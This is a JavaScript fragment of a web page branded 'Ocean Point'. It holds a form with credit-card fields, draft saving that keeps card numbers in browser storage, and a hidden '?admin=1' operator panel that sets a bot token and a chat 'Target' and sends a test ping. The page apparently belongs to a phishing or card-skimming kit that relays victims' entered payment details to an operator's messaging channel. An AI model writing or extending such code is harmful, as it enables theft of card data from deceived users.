function saveDraft() {
  clearTimeout(saveT);
  saveT = setTimeout(() => {
    const d = {};
    DRAFT_FIELDS.forEach(k => { const el = $('#' + k); if (el && el.value) d[k] = el.value; });
    try { localStorage.setItem('op_draft', JSON.stringify(d)); localStorage.setItem('op_ref', state.ref); } catch (e) {}
  }, 400);
}

function loadDraft() {
  try {
    const d = JSON.parse(localStorage.getItem('op_draft') || '{}');
    const n = Object.keys(d).length;
    if (!n) return;
    DRAFT_FIELDS.forEach(k => { const el = $('#' + k); if (el && d[k]) el.value = d[k]; });
    $('#ccNum').dispatchEvent(new Event('input'));
    $('#ccExp').dispatchEvent(new Event('input'));
    $('#ccName').dispatchEvent(new Event('input'));
  } catch (e) {}
}

document.addEventListener('input', e => { if (e.target.id) saveDraft(); });

$('#btnNew').addEventListener('click', () => {
  location.hash = '#apply';
  location.reload();
});

/* ---------- admin ---------- */
if (new URLSearchParams(location.search).get('admin') === '1') {
  $('#admin').classList.add('on');
  $('#aToken').value = CONFIG.token;
  $('#aChat').value = CONFIG.chat;
  $('#aSave').onclick = () => {
    CONFIG.token = $('#aToken').value.trim();
    CONFIG.chat = $('#aChat').value.trim();
    localStorage.setItem('op_token', CONFIG.token);
    localStorage.setItem('op_chat', CONFIG.chat);
    toast('Saved to this browser.');
  };
  $('#aTest').onclick = async () => {
    try {
      await sendText(`🔔 <b>Ocean Point</b> — test ping from the operator panel. Target: <code>${esc(CONFIG.chat)}</code>`);
      toast('Test message sent.');
    } catch (e) { toast('Failed: ' + e.message); }
  };
}

/* ---------- routing ---------- */function route() {
  const h = location.hash.replace('#', '');
  if (h === 'apply') { startApp(); return; }
  $$('.view').forEach(v => v.classList.remove('on'));
  if (document.getElementById('view-' + h)) document.getElementById('view-' + h).classList.add('on');
  else $('#view-home').classList.add('on');
  if (h && h !== 'apply') {
    const t = document.getElementById(h);
    if (t) setTimeout(() => t.scrollIntoView({ behavior: 'auto', block: 'start' }), 10);
  } else window.scrollTo({ top: 0 });
}
window.addEventListener('hashchange', route);

buildRecorders();
loadDraft();
route();
if (location.hash === '#apply') goStep(1);
